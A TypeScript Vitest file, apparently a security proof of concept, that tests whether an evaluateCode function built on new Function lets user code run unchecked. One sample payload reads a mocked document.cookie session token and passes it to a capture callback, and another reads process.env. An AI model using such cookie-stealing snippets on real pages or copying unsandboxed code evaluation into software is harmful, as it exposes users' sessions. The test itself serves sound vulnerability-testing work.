import { describe, it, expect, vi } from "vitest";
import { evaluateCode } from "./evaluateCode";

describe("evaluateCode PoC", () => {
  it("demonstrates arbitrary code execution via new Function", () => {
    // Mock global document and cookie
    const mockCookie = "session=secret_token";
    global.document = {
      cookie: mockCookie
    } as any;

    const captured: string[] = [];
    const scope = {
      capture: (val: string) => captured.push(val)
    };

    // User code that steals cookies and calls an external function
    const maliciousCode = `
      const stolenCookie = document.cookie;
      capture(stolenCookie);

      // We can also define one of the expected functions to do more
      function draw(K) {
        capture('draw called');
      }
    `;

    const result = evaluateCode(maliciousCode, scope);

    expect(result.error).toBeNull();
    expect(captured).toContain(mockCookie);

    if (result.code?.draw) {
        result.code.draw({} as any);
    }
    expect(captured).toContain('draw called');
  });

  it("can access global objects like process in some environments", () => {
    // In a browser this wouldn't work, but in Node/Vitest it might
    // unless it's strictly sandboxed.
    const maliciousCode = `
      if (typeof process !== 'undefined') {
        exports.env = process.env.NODE_ENV;
      }
    `;

    const result = evaluateCode(maliciousCode);
    expect(result.error).toBeNull();
    // result.code contains exports which we populated
    expect((result.code as any).env).toBeDefined();
  });
});
